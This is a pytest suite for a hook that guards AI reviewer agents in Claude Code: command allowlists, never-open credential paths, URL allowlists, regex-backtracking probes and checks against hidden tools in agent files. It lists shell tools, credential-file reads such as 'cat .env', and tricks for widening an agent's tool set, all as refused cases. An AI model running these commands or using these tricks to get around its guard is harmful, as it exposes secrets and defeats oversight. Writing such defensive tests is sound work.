        "python",
        "python3",
        "node",
        "pnpm",
        "npx",
        "npm",
        "yarn",
        "corepack",
        "curl",
        "wget",
        "ssh",
        "cat",
        "ls",
        "echo",
        "printf",
        "export",
        "unset",
        "read",
        "declare",
        "set",
    },
    "git": {
        "apply",
        "am",
        "archive",
        "checkout",
        "switch",
        "restore",
        "worktree",
        "config",
        "stash",
        "difftool",
        "credential",
        "push",
        "pull",
        "clone",
        "commit",
        "reset",
        "clean",
        "remote",
        "submodule",
        "ls-remote",
        "send-email",
        "merge",
        "rebase",
        "cherry-pick",
        "tag",
        "gc",
    },
    "gh": {
        "auth",
        "api",
        "config",
        "secret",
        "extension",
        "alias",
        "gist",
        "repo",
        "run",
        "workflow",
    },
    "options": {
        "--output",
        "--ext-diff",
        "--textconv",
        "-O",
        "--open-files-in-pager",
        "--no-index",
        "-f",
        "-c",
        "--config-env",
        "-C",
        "--git-dir",
        "--work-tree",
        "--exec-path",
        "--web",
        "-w",
        "-R",
        "--repo",
        "-e",
        "--file",
        "--output=",
    },
}


def test_the_allowlist_names_no_program_that_writes_a_file_or_runs_another():
    """No entry holds a program, subcommand or option of criteria 5 and 10."""
    for entry in allowlist()["commands"]:
        program, rest = entry["words"][0], entry["words"][1:]
        assert program not in NEVER_ON_A_LIST["programs"], entry
        if program == "git":
            assert rest[0] not in NEVER_ON_A_LIST["git"], entry
            assert not any(word.startswith("-") for word in rest[:1]), entry
        if program == "gh":
            assert rest[0] not in NEVER_ON_A_LIST["gh"], entry
        assert not set(entry["options"]) & NEVER_ON_A_LIST["options"] - {"-w"}, entry
        assert set(entry["agents"]) <= set(REVIEWERS), entry
        assert all(re.fullmatch(r"[A-Za-z0-9._/:@=,+%^-]+", word) for word in entry["words"])


def test_the_allowlist_has_the_listed_entries_and_agents():
    """The lists: ruff only for the code reviewer; grep, ls-files, check-ignore as documented."""
    by_words = {" ".join(entry["words"]): set(entry["agents"]) for entry in allowlist()["commands"]}
    assert by_words[".venv/Scripts/ruff.exe check --no-fix ."] == {"code-reviewer"}
    assert by_words[".venv/Scripts/ruff.exe format --check ."] == {"code-reviewer"}
    assert by_words["git check-ignore"] == {"legal-reviewer"}
    assert by_words["git grep"] == set(NOT_CODE)
    assert by_words["git ls-files"] == set(NOT_CODE)
    assert by_words["git fetch origin main"] == set(REVIEWERS)
    assert not any("mktemp" in key or "archive" in key or key.startswith("cd") for key in by_words)


def test_the_hook_reads_its_allowlist_beside_itself():
    """The data file lies next to the hook, so the Edit deny rules on .claude/hooks/ cover it."""
    assert ALLOWLIST_FILE.parent == HOOK.parent
    assert ALLOWLIST_FILE.is_file()


def test_a_missing_or_broken_allowlist_refuses_the_call(monkeypatch):
    """The hook fails closed: a reviewer call is refused when the data cannot be read."""

    def broken() -> dict:
        """Fail as a missing file would."""
        raise OSError("gone")

    monkeypatch.setattr(guard, "_allowlist", broken)
    assert (
        guard.judge(
            json.dumps(
                event("Bash", {"command": "git status --short"}, "/w/k", "code-reviewer")
            ).encode()
        )
        == "a call this hook cannot read"
    )


# ---- crafted inputs for the lexer and the matcher -------------------------------------------

CRAFTED_COMMANDS = [
    "git log " + "'a' " * 490,
    "git log " + "'" * 1990,
    "git log " + "''" * 995,
    "git log " + "a" * 1990,
    "git log --oneline " + "| " * 990,
    "git grep -n '" + "a" * 1900 + "'",
    "git grep -n " + "a=" * 990,
    "git status --short " + "2>&1 " * 380,
    "git show " + "a:" * 990,
    "git log " + "\\" * 1990,
    "git log " + "\x00" * 1990,
    "git log " + "' " * 995,
    "gh pr view " + "1" * 1980,
]


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("command", CRAFTED_COMMANDS)
def test_crafted_reviewer_commands_are_judged_quickly_and_refused(command, agent):
    """The lexer and the matcher run in linear time; every crafted command gets its verdict."""
    started = time.perf_counter()
    reason = shell(command, agent)
    assert time.perf_counter() - started < 2
    assert reason in (not_listed(agent), "a command too long for the guard to judge"), command


LONG_BUT_LISTED = [
    "git log " + "-n 1 " * 390,
    "git diff HEAD -- " + "a/" * 990,
    "gh pr list --head " + "a" * 1980,
]


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("command", LONG_BUT_LISTED)
def test_long_listed_commands_run_in_linear_time(command, agent):
    """A long command that matches its entry (repeated options, a long path) is allowed fast."""
    started = time.perf_counter()
    assert shell(command, agent) is None
    assert time.perf_counter() - started < 2


def test_the_slowest_reviewer_command_passes_the_hook_process_in_time(tmp_path):
    """The hook as a process, child included, refuses a crafted reviewer command quickly."""
    call = event("Bash", {"command": "git log " + "'a' " * 490}, str(tmp_path), "code-reviewer")
    started = time.perf_counter()
    result = run_hook(json.dumps(call).encode("utf-8"), tmp_path)
    assert time.perf_counter() - started < 4
    assert result.returncode == 2
    message = result.stderr.decode("utf-8")
    assert "not on the code-reviewer's command allowlist" in message
    assert "'a'" not in message


def test_the_hook_process_allows_a_listed_reviewer_command(tmp_path):
    """A listed command exits 0 without output."""
    call = event("Bash", {"command": "git status --short"}, str(tmp_path), "legal-reviewer")
    result = run_hook(json.dumps(call).encode("utf-8"), tmp_path)
    assert result.returncode == 0, result.stderr.decode("utf-8")
    assert not result.stdout and not result.stderr


# ---- the tripwire's false refusals pass for the reviewers (criterion 12) --------------------

FALSE_REFUSALS = [
    ("git grep -n -E '[0-9]{2,}' -- src/", "the brace in a pattern"),
    ("git grep -n -E '@example\\.com$'", "a dollar sign in a pattern"),
    ("git grep -n GH_TOKEN src/", "a GH_ name"),
    ("git grep -n 'HOME='", "HOME with an equals sign"),
    ("git grep -n -w home docs/", "the word home"),
    ("git grep -n -w source .claude/", "the word source"),
    ("git grep -n git-credential .claude/hooks/", "git-credential"),
    ("git log -S GIT_CONFIG_COUNT --oneline", "a GIT_ name"),
    ("git log --oneline | grep -n 'git-credential'", "git-credential after a pipe"),
    ("git grep -n 'a`b' -- src/", "a backtick in single quotes"),
]


@pytest.mark.parametrize(("command", "why"), FALSE_REFUSALS, ids=lambda value: value[:30])
def test_the_tripwires_false_refusals_pass_for_the_reviewers(command, why):
    """Quoted text is data: the legal and security reviewers run each of these."""
    for agent in NOT_CODE:
        assert shell(command, agent) is None, why


def test_the_jq_object_form_stays_refused_as_intended():
    """gh's jq object form is refused on purpose (criterion 10), not a false refusal."""
    command = "gh pr view 11 --json comments --jq '{n: (.comments | length)}'"
    for agent in REVIEWERS:
        assert shell(command, agent) == not_listed(agent)


@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
@pytest.mark.parametrize("command", REFUSED_COMMANDS)
def test_shell_refuses_never_open_paths_key_dumps_and_pr_checkouts(command, tool):
    """Shell commands that name a never-open path, print keys or check out a PR are refused."""
    assert verdict(tool, {"command": command}, POSIX)


@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
@pytest.mark.parametrize("command", ALLOWED_COMMANDS)
def test_shell_allows_the_reviewers_commands(command, tool):
    """The reviewers' own commands and ordinary work still run."""
    assert verdict(tool, {"command": command}, POSIX) is None


# ---- WebFetch -------------------------------------------------------------------------------

ALLOWED_URLS = [
    "https://eur-lex.europa.eu/legal-content/EN/TXT/?uri=CELEX:32016R0679",
    "https://eur-lex.europa.eu/legal-content/DE/TXT/?uri=CELEX:32024R1689",
    "https://eur-lex.europa.eu/eli/reg/2016/679/oj",
    "https://edpb.europa.eu/our-work-tools/our-documents/guidelines_en",
    "https://www.gesetze-im-internet.de/ttdsg/__25.html",
    "https://creativecommons.org/licenses/by/4.0/legalcode",
    "https://opendatacommons.org/licenses/odbl/1-0/",
    "https://www.openstreetmap.org/copyright",
    "https://open-meteo.com/en/terms",
    "https://developer.ticketmaster.com/support/terms-of-use/",
    "https://transitous.org/api/",
    "https://openrouter.ai/terms",
    "https://pypi.org/pypi/streamlit/json",
]
REFUSED_URLS = [
    "http://openrouter.ai/terms",
    "https://example.com/",
    "https://wiki.openstreetmap.org/wiki/Overpass_API",
    "https://openrouter.ai.evil.example/terms",
    "https://openrouter.ai./terms",
    "https://OPENROUTER.AI/terms",
    "https://user@openrouter.ai/terms",
    "https://openrouter.ai:8443/terms",
    "https://104.18.2.1/terms",
    "https://[2606:4700::1]/terms",
    "https://xn--openrouter-abc.ai/terms",
    "https://openrouter.ai/terms?k=abc",
    "https://openrouter.ai/terms#section",
    "https://eur-lex.europa.eu/legal-content/EN/TXT/?uri=CELEX:32016R0679&x=1",
    "https://eur-lex.europa.eu/legal-content/EN/TXT/?uri=celex:32016R0679",
    "https://eur-lex.europa.eu/search.html?text=age",
    "https://pypi.org/project/streamlit/",
    "https://pypi.org/pypi/streamlit/json?x=1",
    "https://openrouter.ai/terms page",
    "",
    "ftp://openrouter.ai/terms",
]


@pytest.mark.parametrize("url", ALLOWED_URLS)
def test_legal_reviewer_fetches_its_allowlist(url):
    """Pages on the legal reviewer's allowlist are fetched."""
    assert verdict("WebFetch", {"url": url, "prompt": "licence"}, POSIX, "legal-reviewer") is None


@pytest.mark.parametrize("url", REFUSED_URLS)
def test_legal_reviewer_cannot_fetch_off_its_allowlist(url):
    """Other hosts, http, user info, ports, IP literals, punycode, queries and fragments fail."""
    assert verdict("WebFetch", {"url": url, "prompt": "licence"}, POSIX, "legal-reviewer")


@pytest.mark.parametrize("agent", [None, "web-fetch", "general-purpose"])
def test_other_callers_are_not_limited_by_the_legal_allowlist(agent):
    """The WebFetch allowlist binds the legal reviewer only (owner decision 2026-12-15)."""
    call = {"url": "https://docs.github.com/en/site-policy", "prompt": "terms"}
    assert verdict("WebFetch", call, POSIX, agent) is None


def test_unknown_tools_pass():
    """Tools the matcher does not name are left to Claude Code's own rules."""
    assert verdict("TodoWrite", {"todos": []}, POSIX) is None


# ---- the agents' tool sets ------------------------------------------------------------------

AGENTS = sorted((ROOT / ".claude" / "agents").glob("*.md"))
TOOLS_LINE = r"tools: [A-Za-z]+(, [A-Za-z]+)*"


def front_matter_lines(text: str) -> list[str]:
    """Return the lines between an agent file's opening and closing "---"."""
    lines = text.splitlines()
    assert lines[0] == "---", "an agent file starts with its front matter"
    return lines[1 : lines.index("---", 1)]


def tools_line_problem(text: str) -> str | None:
    """Say why an agent's tools line is not one plain list of names, or None."""
    lines = front_matter_lines(text)
    tools = [i for i, line in enumerate(lines) if line.startswith("tools")]
    if len(tools) != 1:
        return "not exactly one tools line"
    if not re.fullmatch(TOOLS_LINE, lines[tools[0]]):
        return "not a plain list of names"
    after = lines[tools[0] + 1 : tools[0] + 2]
    if after and after[0][:1].isspace():
        return "a continued line would add hidden tools"
    return None


@pytest.mark.parametrize("path", AGENTS, ids=lambda path: path.name)
def test_every_agent_has_one_plain_tools_line(path):
    """A tools line is one plain list of names: no folded line, escape code or YAML list."""
    assert tools_line_problem(path.read_text(encoding="utf-8")) is None


@pytest.mark.parametrize(
    "front",
    [
        "tools: Read, Grep, Glob, Bash\n  , Edit",
        'tools: "Read, Grep, Glob, Ba\\x73h"',
        "tools: Read, Grep,\n  Glob, Edit",
        "tools:\n  - Read\n  - Edit",
        "tools: [Read, Edit]",
        "tools: Read\ntools: Read, Edit",
    ],
)
def test_the_tools_check_catches_hidden_tools(front):
    """The check fails on each way R6 (T1.10) found to widen a tools line."""
    assert tools_line_problem(f"---\nname: x\n{front}\n---\nbody")


FRONT_MATTER_KEYS = ["name", "description", "tools"]


def front_matter_keys(text: str) -> list[str]:
    """Return the key of every front-matter line, in order (a blank key for an indented line)."""
    return [line.split(":", 1)[0].strip() for line in front_matter_lines(text)]


@pytest.mark.parametrize("path", AGENTS, ids=lambda path: path.name)
def test_every_agent_front_matter_is_name_description_tools(path):
    """The front matter holds exactly name, description and tools, so no setting slips in."""
    assert front_matter_keys(path.read_text(encoding="utf-8")) == FRONT_MATTER_KEYS


@pytest.mark.parametrize(
    "extra", ["description: x", "permissionMode: acceptEdits", "model: x", "hooks: {}"]
)
def test_the_front_matter_check_catches_an_added_line(extra):
    """A second description or a new setting after the tools line fails the check."""
    text = "---\nname: x\ndescription: y\ntools: Read\n" + extra + "\n---\nbody"
    assert front_matter_keys(text) != FRONT_MATTER_KEYS


def front_matter_tools_line(path: Path) -> str:
    """Return an agent's tools line."""
    lines = front_matter_lines(path.read_text(encoding="utf-8"))
    return next(line for line in lines if line.startswith("tools:"))


@pytest.mark.parametrize("path", AGENTS, ids=lambda path: path.name)
def test_every_agent_description_names_the_block(path):
    """No agent says its rules are only in its prompt; each names the settings and the hook."""
    description = next(
        line
        for line in front_matter_lines(path.read_text(encoding="utf-8"))
        if line.startswith("description:")
    )
    assert "technical block" not in description
    assert "`.claude/settings.json` and the guard hook" in description
    assert "T1.7" in description
    if "Bash" in front_matter_tools_line(path):
        assert "only as a tripwire" not in description
        assert "(T1.14" in description and "command allowlist" in description
        assert "`docs/LEGAL_COMPLIANCE.md` 2.9" in description


def test_security_reviewer_proposes_guard_cases_as_tests():
    """Attack cases the guard judges are proposed as tests, not run from the scratch folder."""
    text = (ROOT / ".claude" / "agents" / "security-reviewer.md").read_text(encoding="utf-8")
    step3 = text[text.index("## Step 3") : text.index("## Run the checks")]
    assert "**Cases on never-open paths or the guard**" in step3
    assert "(owner decision 2026-12-15, T1.7)" in step3
    assert "names, builds or encodes a never-open path" in step3
    assert "reads, imports, runs or writes `.claude/settings.json` or anything under" in step3
    assert "is a proposed test for `tests/test_claude_guard.py` of the PR under audit" in step3
    assert "scratch" not in step3.replace("create a scratch folder", "")


# ---- the hook as a process ------------------------------------------------------------------


def run_hook(payload: bytes, project: Path) -> subprocess.CompletedProcess:
    """Run the hook as Claude Code does, with one call on stdin."""
    home = str(project / "home")
    env = {"CLAUDE_PROJECT_DIR": str(project), "PATH": "", "HOME": home, "USERPROFILE": home}
    if sys.platform == "win32":
        env["SYSTEMROOT"] = "C:\\Windows"
    return subprocess.run(
        [sys.executable, "-I", "-S", str(HOOK)],
        input=payload,
        capture_output=True,
        env=env,
        timeout=30,
        check=False,
    )


def test_hook_process_refuses_with_exit_2_and_names_only_the_rule(tmp_path):
    """A refused call exits 2; the message names the rule, never the file's content."""
    secret = tmp_path / ".streamlit" / "secrets.toml"
    secret.parent.mkdir()
    secret.write_text('DUMMY = "dummy-content-not-a-key"\n', encoding="utf-8")
    call = event("Read", {"file_path": str(secret)}, str(tmp_path))
    result = run_hook(json.dumps(call).encode("utf-8"), tmp_path)
    assert result.returncode == 2
    message = result.stderr.decode("utf-8")
    assert "never-open path (.streamlit/secrets.toml)" in message
    assert "dummy-content" not in message and not result.stdout


def test_hook_process_allows_with_exit_0(tmp_path):
    """An allowed call exits 0 without output."""
    call = event("Read", {"file_path": str(tmp_path / "README.md")}, str(tmp_path))
    result = run_hook(json.dumps(call).encode("utf-8"), tmp_path)
    assert result.returncode == 0
    assert not result.stdout and not result.stderr


@pytest.mark.parametrize("payload", [b"", b"not json", b"[1, 2]", b'{"tool_input": 5}'])
def test_hook_process_fails_closed_on_input_it_cannot_read(payload, tmp_path):
    """A call the hook cannot read is refused, not let through."""
    assert run_hook(payload, tmp_path).returncode == 2


OPEN = "never-open path (.env)"
CHECKOUT = "checking out a PR"
COMPLEX = "a pattern too long or complex for the guard to judge"
REACH = "a pattern that could reach a never-open path"
NOT_LISTED = not_listed("legal-reviewer")
TOO_LONG = "a command too long for the guard to judge"
# Each crafted input with the verdicts it may get: (None, COMPLEX) where the probe loop's deadline
# decides, so a fast wrong "allow" of a refused input still fails the test.
SLOW_INPUTS = [
    ("Bash", {"command": "echo credential " + "git --namespace git " * 790 + "x"}, None, (None,)),
    ("Bash", {"command": "git" + " --namespace -a" * 24 + " x credential"}, None, (None,)),
    ("Bash", {"command": "git" + " --namespace -a" * 24 + " x"}, "legal-reviewer", (NOT_LISTED,)),
    ("Bash", {"command": "git" + " --git-dir" * 45 + " :credential"}, None, (None,)),
    ("Bash", {"command": "git" + " --git-dir" * 45 + " x"}, "legal-reviewer", (NOT_LISTED,)),
    ("Bash", {"command": "git check-ignore" + " ---" * 30 + "; cat .env"}, None, (OPEN,)),
    ("Bash", {"command": "git" + " -c" * 45 + " x; git checkout FETCH_HEAD"}, None, (CHECKOUT,)),
    ("Bash", {"command": "git check-ignore" + " -a" * 995 + "; cat .env"}, None, (OPEN,)),
    ("Bash", {"command": "git" + " --/git" * 2280 + "; cat .env"}, None, (OPEN,)),
    ("Bash", {"command": "(env -" * 2666 + " x="}, None, (None,)),
    (
        "Bash",
        {"command": "git" + " -c git" * 2270 + "; git show HEAD:.claude/hooks/guard.py"},
        None,
        (None,),
    ),
    (
        "Glob",
        {"pattern": "{,?/?/?/?/?/?/?/?/?/?/?/?}**{?,[!!],[!@]}**{?,[!!],[!@]}**{?,[!!],[!@]}*?*!"},
        None,
        (None, COMPLEX),
    ),
    (
        "Glob",
        {
            "pattern": "{,?/?/?/?/?/?/?/?/?/?/?/?}**{?,[!!],[!@]}**{?,[!!],[!@]}**"
            "{?,[!!],[!@]}*[!!]*!"
        },
        None,
        (None, COMPLEX),
    ),
    (
        "Grep",
        {"pattern": "x", "glob": "{,?/?/?/?/?/?/?/?/?/?/?/?}**{?,[!!]}**{?,[!!]}**{?,[!!],??}*?*!"},
        None,
        (None, COMPLEX),
    ),
    ("Bash", {"command": "git" + " --git" * 2600 + " .claude/hooks; cat .env"}, None, (OPEN,)),
    ("Bash", {"command": "git" + " git" * 3900 + " x; cat .env"}, None, (OPEN,)),
    ("Bash", {"command": "x" + " git checkout" * 1200 + " x; cat .env"}, None, (OPEN,)),
    (
        "Bash",
        {"command": "git fetch origin pull/1/head" + ">a1" * 30 + " x; curl x"},
        "legal-reviewer",
        (NOT_LISTED,),
    ),
    ("Bash", {"command": "python -" + "c" * 15000 + "1"}, "legal-reviewer", (TOO_LONG,)),
    ("Bash", {"command": "git" + " --/git" * 2285 + " x"}, "legal-reviewer", (TOO_LONG,)),
    ("Glob", {"pattern": ("{" + "," * 46 + "}") * 4 + "*.toml"}, None, (COMPLEX, REACH)),
    (
        "Grep",
        {"pattern": "x", "glob": ("{" + "," * 43 + "}") * 4 + "**/d?ta/f?edback/*"},
        None,
        (COMPLEX,),
    ),
    ("Bash", {"command": "git -C x " * 1700 + "fetch"}, "legal-reviewer", (TOO_LONG,)),
    (
        "Glob",
        {"pattern": "{{**?**?**?*?*?!/a/a/a/a/a/a/a/a/a/a,d?ta/m?mory/x?json}}"},
        None,
        (REACH, COMPLEX),
    ),
    ("Glob", {"pattern": "*{,}" * 9 + "q"}, None, (COMPLEX,)),
    ("Grep", {"pattern": "x", "glob": "*a" * 40 + "q"}, None, (COMPLEX,)),
    ("Glob", {"pattern": "********x" + "/z" * 82}, None, (COMPLEX,)),
    ("Glob", {"pattern": "*/" * 11 + ".e?v"}, None, (COMPLEX,)),
    ("Bash", {"command": "node -" + "p" * 15000 + "1"}, "legal-reviewer", (TOO_LONG,)),
]


@pytest.mark.parametrize(("tool", "tool_input", "agent", "expected"), SLOW_INPUTS)
def test_crafted_inputs_are_judged_quickly(tool, tool_input, agent, expected):
    """Inputs built to make a regex backtrack are judged a margin below the child's timeout."""
    limit = guard.JUDGE_TIMEOUT - 1  # a margin below the child's timeout
    assert guard.PROBE_DEADLINE < limit
    for _ in range(3):  # a busy machine can stall one run, so up to three are timed
        started = time.perf_counter()
        reason = verdict(tool, tool_input, POSIX, agent)
        elapsed = time.perf_counter() - started
        assert reason in expected
        if elapsed < limit:
            break
    assert elapsed < limit


def test_the_slowest_crafted_command_passes_the_hook_process_in_time(tmp_path):
    """The hook as a process, child included, allows the slowest crafted command in time."""
    call = event("Bash", {"command": "(env -" * 2666 + " x="}, str(tmp_path))
    for _ in range(3):  # a busy machine can stall one run; the child refuses what it cannot finish
        result = run_hook(json.dumps(call).encode("utf-8"), tmp_path)
        if result.returncode == 0:
            break
    assert result.returncode == 0, result.stderr.decode("utf-8")
    assert not result.stdout and not result.stderr


class _Finished:
    """A stand-in for subprocess.run's result."""

    def __init__(self, returncode: int, stdout: bytes) -> None:
        """Keep the exit code and output a child might give."""
        self.returncode = returncode
        self.stdout = stdout


@pytest.mark.parametrize(
    "outcome",
    [
        OSError("no python"),
        _Finished(1, b""),
        _Finished(0, b"x"),
        _Finished(2, b""),
        _Finished(3, b"x"),
        _Finished(-9, b""),
        _Finished(3221225786, b""),
    ],
)
def test_a_child_that_fails_or_answers_oddly_refuses_the_call(outcome, monkeypatch):
    """Only exit 0 without output allows; a child that cannot start or answers oddly refuses."""

    def fake_run(*args, **kwargs):
        """Raise or return the outcome under test."""
        if isinstance(outcome, Exception):
            raise outcome
        return outcome

    monkeypatch.setattr(guard.subprocess, "run", fake_run)
    assert guard.judge_in_child(b"{}") == "a call this hook cannot read"


def test_a_clean_allow_from_the_child_allows(monkeypatch):
    """Exit 0 without output is the one answer that lets a call run."""
    monkeypatch.setattr(guard.subprocess, "run", lambda *args, **kwargs: _Finished(0, b""))
    assert guard.judge_in_child(b"{}") is None


class _Stdin:
    """A stand-in for sys.stdin with a byte buffer."""

    buffer = io.BytesIO(b"{}")


def test_an_unexpected_error_in_the_parent_refuses(monkeypatch):
    """An error the parent did not foresee ends in exit 2, not in a crash that lets the call run."""

    def broken(payload: bytes) -> str | None:
        """Fail as an unforeseen bug would."""
        raise ValueError("unforeseen")

    monkeypatch.setattr(guard, "judge_in_child", broken)
    monkeypatch.setattr(guard.sys, "stdin", _Stdin())
    assert guard.main([]) == guard.REFUSED


def test_a_call_not_judged_in_time_is_refused(monkeypatch):
    """The child process that judges a call is stopped at the timeout and the call refused."""
    monkeypatch.setattr(guard, "JUDGE_TIMEOUT", 0.001)
    call = event("Read", {"file_path": "/w/k/README.md"}, "/w/k")
    reason = guard.judge_in_child(json.dumps(call).encode("utf-8"))
    assert reason == "a call too slow for the guard to judge"


def test_the_probe_loop_stops_at_its_deadline(monkeypatch):
    """A pattern whose probes take longer than the deadline is refused, not judged on."""
    monkeypatch.setattr(guard, "PROBE_DEADLINE", -1)
    reason = verdict("Glob", {"pattern": "src/**/*.py"}, POSIX)
    assert reason == "a pattern too long or complex for the guard to judge"


def test_the_hook_judges_well_inside_claude_codes_timeout():
    """The hook's own limit is below the timeout in the settings, so the hook refuses first."""
    settings = json.loads((ROOT / ".claude" / "settings.json").read_text(encoding="utf-8"))
    hooks = [hook for entry in settings["hooks"]["PreToolUse"] for hook in entry["hooks"]]
    assert all(guard.JUDGE_TIMEOUT + 2 <= hook["timeout"] for hook in hooks)


def test_overlong_commands_are_refused():
    """A shell command past the length limit is refused rather than judged slowly."""
    command = "echo " + "a" * 20000
    assert (
        verdict("Bash", {"command": command}, POSIX) == "a command too long for the guard to judge"
    )


def test_legal_reviewer_git_minus_c_is_still_refused():
    """git -c (a setting) stays refused for the legal reviewer in every spelling."""
    url = "remote.origin.url=https://example.com/x.git"
    for command in (
        f"git -c {url} fetch origin pull/1/head",
        f"git -c x=y -c {url} fetch origin pull/1/head",
        f"GIT -c {url} fetch origin pull/1/head",
        f'"git" -c {url} fetch origin pull/1/head',
        f"gi''t -c {url} fetch origin pull/1/head",
        f"git.exe -c {url} fetch origin pull/1/head",
        f"git '-c' {url} fetch origin pull/1/head",
        f'git "-c" {url} fetch origin pull/1/head',
        f"git -\\c {url} fetch origin pull/1/head",
        f"git -C src -c {url} fetch origin pull/1/head",
        "git --config-env=remote.origin.url=X fetch origin pull/1/head",
        f"GIT.EXE -c {url} fetch origin pull/1/head",
        "git -C ../other fetch origin pull/1/head",
    ):
        reason = verdict("Bash", {"command": command}, POSIX, "legal-reviewer")
        assert reason == not_listed("legal-reviewer"), command


# ---- the agent files and the allowlist agree (T1.14, criterion 2) ---------------------------

AGENT_DIR = ROOT / ".claude" / "agents"
PLACEHOLDERS = [
    ("<run SHA>", SHORT_SHA),
    ("<head SHA>", SHA),
    ("<blob id>", SHA),
    ("<SHA>", SHA),
    ("<path>", "src/config.py"),
    ("<that name>", "feature/t1.14-x"),
    ("<branch>", "feature/t1.14-x"),
    ("<pattern>", "requests"),
    ("<n>", "11"),
]
NEVER_RUN = ("gh api", "gh pr comment --edit-last", "git -C", "git archive")
POSTING = "gh pr comment 11 --body-file -"
LISTING_HEAD = ".venv/Scripts/python.exe -I -B -"
COMMAND_START = re.compile(r"^(git|gh|\.venv/Scripts/(python|ruff)\.exe) ")


def documented_commands(agent: str) -> list[str]:
    """Return every command an agent file documents (backticked or fenced), values filled in."""
    text = (AGENT_DIR / f"{agent}.md").read_text(encoding="utf-8")
    found = re.findall(r"`([^`\n]+)`", text)
    for block in re.findall(r"```[a-z]*\n(.*?)```", text, re.S):
        found += block.splitlines()
    commands = []
    for span in found:
        span = span.strip()
        if not COMMAND_START.match(span) or span.startswith(LISTING_HEAD):  # the listing: pinned
            continue
        for name, value in PLACEHOLDERS:
            span = span.replace(f"?{name}", "\0").replace(name, value).replace("\0", f"?{name}")
        if span not in commands:
            commands.append(span)
    return commands


def table_key(command: str) -> str:
    """Return the program and subcommand words that key a command in the table."""
    words = command.split()
    return " ".join(words[: 3 if words[0] == "gh" else 2 if words[0] == "git" else 4])


@pytest.mark.parametrize("agent", REVIEWERS)
def test_every_documented_command_is_allowed_and_has_a_table_example(agent):
    """A command an agent file documents must run for that agent and have an example in ALLOWED."""
    examples = {table_key(c) for c, agents in ALLOWED if agent in agents}
    documented = documented_commands(agent)
    assert documented
    for command in documented:
        if command in NEVER_RUN:
            assert shell(command, agent) == not_listed(agent)
            continue
        if command.startswith(POSTING):
            assert shell(post(agent), agent) is None
            continue
        assert table_key(command) in examples, command
        bare = any(c.startswith(command + " ") for c, agents in ALLOWED if agent in agents)
        assert bare or shell(command, agent) is None, command


@pytest.mark.parametrize("agent", REVIEWERS)
def test_every_allowlist_entry_is_documented_in_the_agent_file(agent):
    """An entry the agent's file does not mention is dead weight a later edit could misuse."""
    documented = documented_commands(agent)
    for entry in allowlist()["commands"]:
        if agent not in entry["agents"]:
            continue
        words = " ".join(entry["words"])
        assert any(table_key(c) == table_key(words) for c in documented), words


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_command_the_file_does_not_allow_is_not_documented(agent):
    """The agent's file names no command that is on no list of its own (not even to run)."""
    allowed_keys = {
        table_key(" ".join(entry["words"]))
        for entry in allowlist()["commands"]
        if agent in entry["agents"]
    }
    for command in documented_commands(agent):
        if command not in NEVER_RUN and not command.startswith(POSTING):
            assert table_key(command) in allowed_keys, command


def test_the_security_reviewers_step_3_names_no_command_to_run():
    """T1.14: Step 3 proposes tests in the report; it holds no shell command."""
    text = (AGENT_DIR / "security-reviewer.md").read_text(encoding="utf-8")
    step3 = text.split("## Step 3", 1)[1].split("\n## ", 1)[0]
    assert "```" not in step3
    assert not [s for s in re.findall(r"`([^`\n]+)`", step3) if COMMAND_START.match(s)]


@pytest.mark.parametrize("agent", REVIEWERS)
def test_commands_in_the_agent_files_use_single_quotes(agent):
    """A documented command with double quotes would be refused; only the pinned jq keeps them."""
    for command in documented_commands(agent):
        if "--jq" not in command:
            assert '"' not in command, command


# ---- security review of T1.14, round 1 ------------------------------------------------------

BARE_EQUALS = [
    "git log -n 1 --format= '--output=out.txt' --format='x'",
    "git log --format= '--ext-diff'",
    "git show --format= '--output=x' HEAD",
    "git log --date= '--output=x'",
    "git log --format= 'HEAD'",
]


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("command", BARE_EQUALS)
def test_a_bare_equals_option_cannot_swallow_the_next_word(agent, command):
    """`--format=` alone must not take a quoted word as its value and hide an option behind it."""
    assert shell(command, agent) == not_listed(agent)
    assert shell("git log --format='%h %s'", agent) is None
    assert shell("git log --date=iso", agent) is None


@pytest.mark.parametrize("agent", REVIEWERS)
def test_every_equals_option_is_judged_joined(agent):
    """For each option of the allowlist that ends in `=`, the bare name plus a word is refused."""
    for entry in allowlist()["commands"]:
        if agent not in entry["agents"]:
            continue
        for name in entry["options"]:
            if name.endswith("="):
                command = " ".join(entry["words"]) + f" {name} 'x'"
                assert shell(command, agent) == not_listed(agent), command


@pytest.mark.parametrize("pattern", [".gi?/config", ".s?h/*", "_n?trc", ".net?c", ".git-cred*"])
def test_search_probes_cover_the_token_stores(pattern):
    """A glob that avoids the literal name still reaches a token store, so it is refused."""
    assert verdict("Glob", {"pattern": pattern}, POSIX) is not None


# ---- security review of T1.14, round 2 ------------------------------------------------------


@pytest.mark.parametrize(
    "call",
    [
        ("Grep", {"pattern": "url", "path": ".git"}),
        ("Grep", {"pattern": "url", "path": ".git/"}),
        ("Glob", {"pattern": "*", "path": ".git"}),
        ("Grep", {"pattern": "url", "glob": ".git/*"}),
        ("Grep", {"pattern": "url", "glob": "**/.git/**"}),
    ],
)
def test_a_search_in_the_git_folder_is_refused(call):
    """A search of `.git` could print a remote URL that holds a token."""
    tool, tool_input = call
    assert verdict(tool, tool_input, POSIX) is not None


def test_searching_dot_github_stays_allowed():
    """The `.git/` rule does not catch `.github/`."""
    assert verdict("Grep", {"pattern": "uses", "path": ".github"}, POSIX) is None


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("control", ["\x00", "\x0b", "\x1b", "\r", "\x7f"])
def test_a_control_character_in_a_posting_heredoc_is_refused(agent, control):
    """A control character could make the shell see another closing line than the hook does."""
    assert shell(post(agent), agent) is None
    assert shell(post(agent, body=f"line one\n{control}\nline two"), agent) == not_listed(agent)


# ---- security review of PR #38 ---------------------------------------------------------------

NEW_TOKEN_FILES = [
    "{home}/.claude/.credentials.json",
    "{home}/.claude.json",
    ".claude/settings.local.json",
    ".git/config.worktree",
    ".git/modules/x/config",
]


@pytest.mark.parametrize("template", NEW_TOKEN_FILES)
@pytest.mark.parametrize("tool", ["Read", "Edit"])
def test_the_tools_own_token_files_and_git_config_variants_are_never_open(template, tool):
    """Claude Code's credentials, its local settings and every git config file are refused."""
    path = template.format(home=POSIX["home"])
    field = "file_path"
